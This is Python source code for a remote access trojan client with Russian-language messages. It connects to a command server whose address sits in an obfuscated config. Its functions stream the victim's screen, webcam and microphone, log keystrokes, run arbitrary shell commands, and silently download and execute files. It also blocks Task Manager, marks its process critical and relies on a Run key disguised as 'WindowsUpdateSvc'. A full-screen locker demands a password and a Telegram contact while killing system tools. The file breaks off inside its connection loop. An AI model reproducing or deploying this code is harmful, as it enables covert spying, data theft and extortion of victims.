import sys, os, time, json, socket, threading, asyncio, ssl, base64, subprocess, ctypes, webbrowser, collections, tempfile
import platform, getpass, shutil, re, random, io, queue
from concurrent.futures import ThreadPoolExecutor

print("[BOOT] Starting client...", flush=True)

try: import winreg
except ImportError: winreg = None
try: import websockets
except ImportError: 
    print("[FATAL] websockets not installed", flush=True)
    sys.exit(1)
try: import cv2
except ImportError: cv2 = None
try: import numpy as np
except ImportError: np = None
try: import sounddevice as sd
except ImportError: sd = None
try: import psutil
except ImportError: psutil = None
try: import tkinter as tk
except ImportError: HAVE_TK = False
else: HAVE_TK = True
try: import sqlite3
except ImportError: sqlite3 = None
try: import win32crypt
except ImportError: win32crypt = None
try: import keyboard
except ImportError: keyboard = None
try: import pygame
except ImportError: pygame = None
try: import winsound
except ImportError: winsound = None
try: from pycaw.pycaw import AudioUtilities
except ImportError: AudioUtilities = None
try:
    from PIL import Image, ImageTk
    HAVE_PIL = True
except ImportError:
    HAVE_PIL = False

print(f"[BOOT] Imports done. PIL={HAVE_PIL}", flush=True)

CFG_B64 = "CFG_B64"
CFG_KEY = "CFG_KEY"

def get_config():
    try:
        decoded = base64.b64decode(CFG_B64.encode()).decode()
        result = "".join(chr(ord(ch) ^ ord(CFG_KEY[i % len(CFG_KEY)])) for i, ch in enumerate(decoded))
        return json.loads(result)
    except Exception as e: 
        print(f"[FATAL] Config decode error: {e}", flush=True)
        return None

cfg = get_config()
if not cfg: 
    print("[FATAL] No config found.", flush=True)
    time.sleep(5)
    sys.exit(1)

SERVER_WS = cfg.get("server", "").strip().rstrip("/")
CLIENT_TOKEN = cfg.get("token", "")
CLIENT_ID = cfg.get("client_id", socket.gethostname().replace(" ", "_").lower())

print(f"[BOOT] Server: {SERVER_WS}", flush=True)
print(f"[BOOT] ID: {CLIENT_ID}", flush=True)

ws_conn = None
ws_loop = None
ws_lock = threading.Lock()
_send_queue = queue.Queue(maxsize=100)

_stream_stop_event = threading.Event()
_mic_stop_event = threading.Event()
_cam_stop_event = threading.Event()
_mic_thread = None
_cam_thread = None
_screen_thread = None

_kl_running = False
_kl_hook = None
_kl_buffer = collections.deque(maxlen=5000)
_locker_window = None

# --- ВШИТАЯ КАРТИНКА СКРИМЕРА ---
SCREAMER_B64 = (
    "data:image/jpeg;base64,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"
)

def _ensure_sender():
    if not hasattr(_ensure_sender, "thread") or not _ensure_sender.thread.is_alive():
        t = threading.Thread(target=_sender_loop, daemon=True)
        t.start()
        _ensure_sender.thread = t

def _sender_loop():
    while True:
        try: kind, payload = _send_queue.get(timeout=1.0)
        except queue.Empty: continue
        with ws_lock:
            conn, loop = ws_conn, ws_loop
        if not conn or not loop or not loop.is_running(): 
            continue
        try:
            fut = asyncio.run_coroutine_threadsafe(conn.send(payload), loop)
            fut.result(timeout=3.0)
        except Exception:
            pass

def send_ws_json(payload):
    _ensure_sender()
    try: data = json.dumps(payload, ensure_ascii=False)
    except: return
    try: _send_queue.put_nowait(("txt", data))
    except queue.Full:
        for _ in range(50):
            try: _send_queue.get_nowait()
            except: break
        try: _send_queue.put_nowait(("txt", data))
        except: pass

def send_ws_bin_direct(payload):
    with ws_lock:
        conn, loop = ws_conn, ws_loop
    if not conn or not loop or not loop.is_running(): return False
    try:
        fut = asyncio.run_coroutine_threadsafe(conn.send(payload), loop)
        fut.result(timeout=2.0)
        return True
    except Exception:
        return False

def effect_shake(duration=5):
    if sys.platform != "win32": return
    def _shake():
        try:
            hwnds = []
            EnumProc = ctypes.WINFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p)
            def cb(hwnd, _):
                if ctypes.windll.user32.IsWindowVisible(hwnd): hwnds.append(hwnd)
                return True
            ctypes.windll.user32.EnumWindows(EnumProc(cb), 0)
            end = time.time() + int(duration)
            while time.time() < end:
                for hwnd in hwnds[:30]:
                    rect = ctypes.wintypes.RECT()
                    ctypes.windll.user32.GetWindowRect(hwnd, ctypes.byref(rect))
                    ctypes.windll.user32.MoveWindow(hwnd, rect.left + random.randint(-15, 15), rect.top + random.randint(-15, 15), rect.right - rect.left, rect.bottom - rect.top, True)
                time.sleep(0.1)
        except: pass
    threading.Thread(target=_shake, daemon=True).start()

def effect_invert(duration=5):
    if sys.platform != "win32": return
    def _invert():
        try:
            hdc = ctypes.windll.user32.GetDC(0)
            ctypes.windll.gdi32.SetROP2(hdc, 6)
            sw = ctypes.windll.user32.GetSystemMetrics(0)
            sh = ctypes.windll.user32.GetSystemMetrics(1)
            ctypes.windll.gdi32.Rectangle(hdc, 0, 0, sw, sh)
            time.sleep(int(duration))
            ctypes.windll.user32.ReleaseDC(0, hdc)
        except: pass
    threading.Thread(target=_invert, daemon=True).start()

def effect_monitor_off(duration=5):
    if sys.platform != "win32": return
    def _off():
        try:
            ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, 2)
            time.sleep(int(duration))
            ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, -1)
        except: pass
    threading.Thread(target=_off, daemon=True).start()

def effect_bsod(duration=5):
    if not HAVE_TK: return
    def _show():
        try:
            root = tk.Tk()
            root.attributes("-fullscreen", True)
            root.attributes("-topmost", True)
            root.configure(bg="#0078D7")
            tk.Label(root, text=":(", font=("Segoe UI", 100, "bold"), fg="white", bg="#0078D7").pack(pady=(60, 20))
            tk.Label(root, text="Твой ПК столкнулся с проблемой и будет перезагружен.", font=("Segoe UI", 22), fg="white", bg="#0078D7", wraplength=800).pack(pady=10)
            tk.Label(root, text="Сбор данных об ошибке... 0% завершено", font=("Segoe UI", 14), fg="white", bg="#0078D7").pack(pady=20)
            root.after(int(duration) * 1000, root.destroy)
            root.mainloop()
        except: pass
    threading.Thread(target=_show, daemon=True).start()

def set_system_mute(mute=True):
    if AudioUtilities:
        try:
            from comtypes import CLSCTX_ALL
            from ctypes import cast, POINTER
            from pycaw.pycaw import IAudioEndpointVolume
            devices = AudioUtilities.GetSpeakers()
            interface = devices.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
            volume = cast(interface, POINTER(IAudioEndpointVolume))
            volume.SetMute(1 if mute else 0, None)
            return True
        except: pass
    return False

def run_screamer():
    if not HAVE_TK: 
        print("[SCREAMER] tkinter not available", flush=True)
        return
    def _show():
        try:
            root = tk.Tk()
            root.attributes("-fullscreen", True)
            root.attributes("-topmost", True)
            root.configure(bg="black")
            if winsound:
                try: winsound.Beep(2500, 800)
                except: pass

            shown = False
            if HAVE_PIL:
                try:
                    raw_b64 = SCREAMER_B64.split(",", 1)[1] if "," in SCREAMER_B64 else SCREAMER_B64
                    raw = base64.b64decode(raw_b64)
                    img = Image.open(io.BytesIO(raw))
                    img.load()
                    img = img.convert("RGB")
                    img = img.resize((root.winfo_screenwidth(), root.winfo_screenheight()), Image.Resampling.LANCZOS)
                    photo = ImageTk.PhotoImage(img)
                    lbl = tk.Label(root, image=photo, bg="black")
                    lbl.image = photo
                    lbl.pack(expand=True)
                    shown = True
                    print("[SCREAMER] image shown", flush=True)
                except Exception as e:
                    print(f"[SCREAMER] PIL error: {e}", flush=True)

            if not shown:
                tk.Label(root, text="БУ!", fg="white", bg="black", font=("Arial", 200, "bold")).pack(expand=True)

            root.after(3000, root.destroy)
            root.mainloop()
        except Exception as e:
            print(f"[SCREAMER] fatal: {e}", flush=True)
    threading.Thread(target=_show, daemon=True).start()

REAPER_ASCII = """
           ;::::;
           ;::::; :;
         ;:::::'   :;
        ;:::::;     ;.
       ,:::::'       ;           OOO\\
       ::::::;       ;          OOOOO\\
       ;:::::;       ;         OOOOOOOO
      ,;::::::;     ;'         / OOOOOOO
    ;:::::::::`. ,,,;.        /  / DOOOOOO
  .';:::::::::::::::::;,     /  /     DOOOO
,::::::;::::::;;;;::::;,   /  /        DOOO
;`::::::`'::::::;;;::::: ,#/  /          DOOO
:`:::::::`;::::::;;::: ;::#  /            DOOO
::`:::::::`;:::::::: ;::::# /              DOO
`:`:::::::`;:::::: ;::::::#/               DOO
:::`:::::::`;; ;:::::::::##                OO
::::`:::::::`;::::::::;:::#                OO
`:::::`::::::::::::;'`:;::#                O
  `:::::`::::::::;' /  / `:#
   ::::::`:::::;'  /  /   `#
"""

def run_locker(password, text, tg_contact):
    global _locker_window
    if not HAVE_TK: return
    if _locker_window and _locker_window.winfo_exists():
        _locker_window.deiconify()
        return

    unlocked = threading.Event()
    _locker_window = tk.Tk()
    _locker_window.title("LOCKER")
    _locker_window.configure(bg="#000000")
    _locker_window.attributes("-fullscreen", True)
    _locker_window.attributes("-topmost", True)

    def block_close(event=None):
        if not unlocked.is_set():
            _locker_window.attributes("-fullscreen", True)
            _locker_window.attributes("-topmost", True)
            return "break"

    _locker_window.protocol("WM_DELETE_WINDOW", block_close)
    _locker_window.bind("<Alt-F4>", block_close)

    frame = tk.Frame(_locker_window, bg="#000000")
    frame.place(relx=0.5, rely=0.5, anchor="center")

    tk.Label(frame, text="!!! ВНИМАНИЕ !!!", font=("Impact", 40, "bold"), fg="red", bg="#000000").pack(pady=(0, 20))
    
    reaper_label = tk.Label(frame, text="", font=("Consolas", 12, "bold"), fg="#ffffff", bg="#000000", justify="left", anchor="w")
    reaper_label.pack(pady=(0, 10))
    
    text_frame = tk.Frame(frame, bg="#000000")
    tk.Label(text_frame, text=text, font=("Consolas", 14, "bold"), fg="#ff3333", bg="#000000", justify="left", wraplength=900).pack(pady=(0, 20))

    entry = tk.Entry(text_frame, font=("Consolas", 18, "bold"), width=30, justify="center", bg="#0a0a0a", fg="#ff0000", insertbackground="#ff0000", relief="flat", bd=10)
    entry.pack(pady=(0, 20))
    entry.focus_force()

    tk.Label(frame, text=f"Контакт: {tg_contact}", fg="#777777", bg="#000000", font=("Consolas", 14, "bold")).pack(pady=10)

    reaper_lines = REAPER_ASCII.strip().split('\n')
    current_line = [0]

    def animate():
        if unlocked.is_set(): return
        if current_line[0] < len(reaper_lines):
            reaper_label.config(text="\n".join(reaper_lines[:current_line[0] + 1]))
            current_line[0] += 1
            reaper_label.config(fg=random.choice(["#ffffff", "#ff0000", "#aaaaaa"]))
            _locker_window.after(50, animate)
        else:
            text_frame.pack(pady=(0, 20))
            entry.focus_force()

    _locker_window.after(300, animate)

    def check(_=None):
        if entry.get().strip() == password:
            unlocked.set()
            _finish()
        else:
            entry.delete(0, tk.END)

    entry.bind("<Return>", check)
    _locker_window.bind("<Return>", check)

    def _finish():
        try:
            if winsound: winsound.PlaySound(None, winsound.SND_PURGE)
            if pygame and pygame.mixer.get_init(): pygame.mixer.music.stop(); pygame.mixer.quit()
        except: pass
        try: _locker_window.destroy()
        except: pass
        globals()["_locker_window"] = None
        if keyboard:
            try: keyboard.unhook_all()
            except: pass

    def _taskkiller():
        while not unlocked.is_set():
            try:
                if psutil:
                    for p in psutil.process_iter(["name"]):
                        if (p.info.get("name") or "").lower() in ("taskmgr.exe","cmd.exe","powershell.exe","regedit.exe","processhacker.exe"):
                            try: p.kill()
                            except: pass
            except: pass
            time.sleep(1.0)

    def _block_keys():
        if keyboard:
            while not unlocked.is_set():
                try:
                    for k in ['alt', 'tab', 'windows', 'ctrl', 'esc', 'f4']:
                        keyboard.block_key(k)
                except: pass
                time.sleep(0.1)

    def _alarm():
        base = os.path.dirname(os.path.abspath(sys.argv[0]))
        ap = os.path.join(base, "alarm.mp3")
        if os.path.exists(ap) and pygame:
            try:
                pygame.mixer.init(); pygame.mixer.music.load(ap); pygame.mixer.music.set_volume(1.0); pygame.mixer.music.play(-1)
                unlocked.wait(); return
            except: pass
        if winsound:
            while not unlocked.is_set():
                try:
                    winsound.Beep(800, 180)
                    if unlocked.is_set(): break
                    winsound.Beep(1200, 180)
                except: pass
                time.sleep(0.1)

    threading.Thread(target=_taskkiller, daemon=True).start()
    threading.Thread(target=_block_keys, daemon=True).start()
    threading.Thread(target=_alarm, daemon=True).start()

    _locker_window.mainloop()

def unlock_locker():
    global _locker_window
    if _locker_window and _locker_window.winfo_exists():
        try: _locker_window.destroy()
        except: pass
        _locker_window = None

def make_critical():
    if sys.platform != "win32": return
    try:
        ctypes.windll.ntdll.RtlSetProcessIsCritical(ctypes.c_bool(True), None, None)
        send_ws_json({"type": "log", "text": "[PROTECT] процесс помечен критическим."})
    except: pass

def disable_taskmgr():
    if not winreg: return
    try:
        k = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(k)
        send_ws_json({"type": "log", "text": "[PROTECT] диспетчер отключён."})
    except: pass

def enable_taskmgr():
    if not winreg: return
    try:
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 0)
        winreg.CloseKey(k)
        send_ws_json({"type": "log", "text": "[PROTECT] диспетчер разблокирован."})
    except: pass

def kill_rat():
    try:
        if winreg:
            k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.DeleteValue(k, "WindowsUpdateSvc")
            winreg.CloseKey(k)
    except: pass
    os._exit(0)

def sys_info(cmd):
    if not psutil:
        send_ws_json({"type": "log", "text": "pip install psutil"})
        return
    try:
        if cmd == "sys_system":
            send_ws_json({"type": "log", "text": f"OS: {platform.system()} {platform.release()}\nCPU: {platform.processor()}\nRAM: {round(psutil.virtual_memory().total / (1024**3), 2)} GB"})
        elif cmd == "sys_cpu":
            send_ws_json({"type": "log", "text": f"CPU: {psutil.cpu_percent()}%\nRAM: {psutil.virtual_memory().percent}%"})
        elif cmd == "sys_disks":
            info = "\n".join(f"{p.device} {p.fstype} {round(p.usage.total / (1024**3), 2)}GB" for p in psutil.disk_partitions() if p.fstype)
            send_ws_json({"type": "log", "text": info or "нет дисков"})
        elif cmd == "sys_procs":
            procs = []
            for p in psutil.process_iter(["pid", "name"]):
                try: procs.append({"pid": p.info["pid"], "name": p.info["name"]})
                except: pass
            send_ws_json({"type": "proc_list", "procs": procs})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"Ошибка: {e}"})

def kill_proc(pid):
    try:
        if psutil:
            psutil.Process(int(pid)).kill()
            send_ws_json({"type": "log", "text": f"[TASKMGR] убит {pid}"})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[TASKMGR] ошибка: {e}"})

def run_file_b64(filename, b64data):
    try:
        b64data = "".join(b64data.split())
        raw = base64.b64decode(b64data, validate=True)
        path = os.path.join(tempfile.gettempdir(), filename)
        with open(path, "wb") as f:
            f.write(raw)
        if not os.path.exists(path) or os.path.getsize(path) == 0:
            send_ws_json({"type": "log", "text": f"[FILE] файл не записался: {path}"})
            return
        ext = os.path.splitext(filename)[1].lower()
        if ext == ".exe":
            flags = getattr(subprocess, "CREATE_NO_WINDOW", 0) | getattr(subprocess, "DETACHED_PROCESS", 0)
            subprocess.Popen([path], creationflags=flags, close_fds=True)
        else:
            os.startfile(path)
        send_ws_json({"type": "log", "text": f"[FILE] запущен: {filename} ({len(raw)} байт)"})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[FILE] ошибка: {e}"})

def start_keylogger():
    global _kl_running, _kl_hook
    if keyboard is None:
        send_ws_json({"type": "log", "text": "[KL] pip install keyboard"})
        return
    if _kl_running: return
    _kl_running = True

    def _on_key(event):
        if not _kl_running: return
        try:
            _kl_buffer.append(event.name)
            if event.name in ("space", "enter", "tab"): _kl_buffer.append(" ")
        except: pass

    try:
        _kl_hook = keyboard.on_press(_on_key, suppress=False)
        send_ws_json({"type": "log", "text": "[KL] запущен."})
    except Exception as e:
        _kl_running = False
        send_ws_json({"type": "log", "text": f"[KL] ошибка: {e}"})

def stop_keylogger():
    global _kl_running, _kl_hook
    if not _kl_running: return
    _kl_running = False
    if _kl_hook and keyboard:
        try: keyboard.unhook(_kl_hook)
        except:
            try: keyboard.unhook_all()
            except: pass
    _kl_hook = None
    _kl_buffer.clear()
    send_ws_json({"type": "log", "text": "[KL] остановлен."})

def kl_flush_worker():
    global _kl_buffer
    while True:
        time.sleep(1.0)
        if not _kl_running: continue
        if _kl_buffer:
            try:
                text = "".join(_kl_buffer)
                _kl_buffer.clear()
                send_ws_json({"type": "log", "text": f"[KL] {text}"})
            except: pass

threading.Thread(target=kl_flush_worker, daemon=True).start()

def _kill_thread(ev, thr):
    ev.set()
    if thr and thr.is_alive():
        thr.join(timeout=1.0)

def stream_screen(fps=15, quality=45, maxw=854):
    if not cv2 or not np: return
    try: import mss
    except ImportError: return
    _stream_stop_event.clear()
    try:
        with mss.mss() as sct:
            mon = sct.monitors[1]
            interval = 1.0 / max(1, fps)
            last_send = 0
            while not _stream_stop_event.is_set():
                t0 = time.time()
                if t0 - last_send < interval:
                    time.sleep(0.005)
                    continue
                img = np.array(sct.grab(mon))
                if img.shape[1] > maxw:
                    r = maxw / img.shape[1]
                    img = cv2.resize(img, (maxw, int(img.shape[0] * r)), interpolation=cv2.INTER_AREA)
                ok, buf = cv2.imencode(".jpg", img, [int(cv2.IMWRITE_JPEG_QUALITY), quality])
                if ok:
                    if send_ws_bin_direct(b"SCREEN:" + buf.tobytes()):
                        last_send = time.time()
                dt = time.time() - t0
                if interval - dt > 0: time.sleep(interval - dt)
    except Exception as e:
        print(f"[SCREEN] error: {e}", flush=True)

def stream_webcam():
    if not cv2: return
    _cam_stop_event.clear()
    cap = cv2.VideoCapture(0, cv2.CAP_DSHOW)
    if not cap.isOpened(): cap = cv2.VideoCapture(0)
    if not cap.isOpened(): 
        send_ws_json({"type": "log", "text": "[CAM] не открылась"})
        return
    cap.set(cv2.CAP_PROP_FRAME_WIDTH, 320)
    cap.set(cv2.CAP_PROP_FRAME_HEIGHT, 240)
    cap.set(cv2.CAP_PROP_FPS, 15)
    cap.set(cv2.CAP_PROP_BUFFERSIZE, 1)
    for _ in range(5): cap.read()
    try:
        while not _cam_stop_event.is_set():
            ret, frame = cap.read()
            if not ret:
                time.sleep(0.01)
                continue
            ok, buf = cv2.imencode(".jpg", frame, [int(cv2.IMWRITE_JPEG_QUALITY), 40])
            if ok:
                if not send_ws_bin_direct(b"WEBCAM:" + buf.tobytes()):
                    time.sleep(0.02)
    except Exception as e:
        print(f"[CAM] error: {e}", flush=True)
    finally: cap.release()

def stream_mic():
    if sd is None: 
        send_ws_json({"type": "log", "text": "[MIC] sounddevice not installed"})
        return
    _mic_stop_event.clear()
    TARGET_RATE = 48000
    mic_queue = queue.Queue(maxsize=8)

    def callback(indata, frames, time_info, status):
        if _mic_stop_event.is_set(): return
        try:
            pcm = (indata * 32767).astype(np.int16)
            if TARGET_RATE != 44100:
                n_out = int(len(pcm) * TARGET_RATE / 44100)
                x_old = np.linspace(0, 1, len(pcm), endpoint=False)
                x_new = np.linspace(0, 1, n_out, endpoint=False)
                pcm = np.interp(x_new, x_old, pcm).astype(np.int16)
            raw = pcm.tobytes()
            if mic_queue.full():
                try: mic_queue.get_nowait()
                except: pass
            mic_queue.put_nowait(raw)
        except: pass

    def _mic_sender():
        while not _mic_stop_event.is_set():
            try:
                chunk = mic_queue.get(timeout=0.5)
                if not send_ws_bin_direct(b"MIC:" + chunk):
                    time.sleep(0.01)
            except queue.Empty: continue
            except: pass

    threading.Thread(target=_mic_sender, daemon=True).start()
    try:
        with sd.InputStream(channels=1, samplerate=44100, dtype="int16",
                            callback=callback, blocksize=512, latency='low'):
            while not _mic_stop_event.is_set(): time.sleep(0.1)
    except Exception as e:
        print(f"[MIC] error: {e}", flush=True)

def _run_cmd_shell(cmd):
    try:
        flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
        full = f'chcp 65001>nul & {cmd}'
        r = subprocess.check_output(full, shell=True, stderr=subprocess.STDOUT, timeout=15, creationflags=flags)
        send_ws_json({"type": "log", "text": r.decode("utf-8", errors="replace")})
    except: pass

def handle_command(cmd):
    parts = cmd.split(" ", 1)
    name = parts[0].lower()
    args = parts[1] if len(parts) > 1 else ""

    if name == "stream":
        p = args.split()
        fps = int(p[0]) if len(p) > 0 and p[0].isdigit() else 15
        qual = int(p[1]) if len(p) > 1 and p[1].isdigit() else 45
        maxw = int(p[2]) if len(p) > 2 and p[2].isdigit() else 854
        _stream_stop_event.set()
        time.sleep(0.2)
        threading.Thread(target=stream_screen, args=(fps, qual, maxw), daemon=True).start()
    elif name == "stop_stream": _stream_stop_event.set()
    elif name == "start_mic":
        _mic_stop_event.set()
        time.sleep(0.2)
        threading.Thread(target=stream_mic, daemon=True).start()
    elif name == "stop_mic": _mic_stop_event.set()
    elif name == "webcam_on":
        _cam_stop_event.set()
        time.sleep(0.2)
        threading.Thread(target=stream_webcam, daemon=True).start()
    elif name == "webcam_off": _cam_stop_event.set()

    elif name == "effect_shake": effect_shake(int(args) if args.isdigit() else 5)
    elif name == "effect_invert": effect_invert(int(args) if args.isdigit() else 5)
    elif name == "effect_monitor": effect_monitor_off(int(args) if args.isdigit() else 5)
    elif name == "bsod": effect_bsod(int(args) if args.isdigit() else 5)
    elif name == "prank_screamer": run_screamer()
    elif name == "open_url":
        url = args.strip()
        if not url.startswith(("http://", "https://")): url = "https://" + url
        webbrowser.open(url)
    elif name == "lock_pc":
        seg = args.split("|||", 2)
        pwd = seg[0].strip() if len(seg) > 0 else "123"
        txt = seg[1] if len(seg) > 1 else "Заблокировано"
        tg = seg[2] if len(seg) > 2 else "@contact"
        threading.Thread(target=run_locker, args=(pwd, txt, tg), daemon=True).start()
    elif name == "unlock_pc": unlock_locker()

    elif name == "make_critical": make_critical()
    elif name == "disable_taskmgr": disable_taskmgr()
    elif name == "enable_taskmgr": enable_taskmgr()
    elif name == "kill_rat": kill_rat()
    elif name == "kill_client": os._exit(0)
    
    elif name == "sound_on": set_system_mute(False)
    elif name == "sound_off": set_system_mute(True)

    elif name == "kl_start": start_keylogger()
    elif name == "kl_stop": stop_keylogger()
    elif name == "kl_clear":
        _kl_buffer.clear()
        send_ws_json({"type": "log", "text": "[KL] буфер очищен."})

    elif name.startswith("sys_"): sys_info(name)
    elif name == "kill_proc": kill_proc(args)

    elif name == "run_file_b64":
        if "|||" in args:
            filename, b64 = args.split("|||", 1)
            threading.Thread(target=run_file_b64, args=(filename, b64), daemon=True).start()
    else:
        threading.Thread(target=_run_cmd_shell, args=(cmd,), daemon=True).start()

async def connect():
    global ws_conn, ws_loop
    ws_loop = asyncio.get_running_loop()
    url = f"{SERVER_WS}/{CLIENT_ID}?token={CLIENT_TOKEN}"
    ssl_ctx = ssl._create_unverified_context() if url.startswith("wss") else None
    
    while True:
        try:
            print(f"[WS] Connecting to {url}...", flush=True)
            async with websockets.connect(url, max_size=200 * 1024 * 1024, ssl=ssl_ctx, ping_interval=20, ping_timeout=20, close_timeout=5, compression=None) as ws:
                try:
                    sock = ws.transport.get_extra_info('socket')
                    if sock: sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                except: pass
                ws_conn = ws
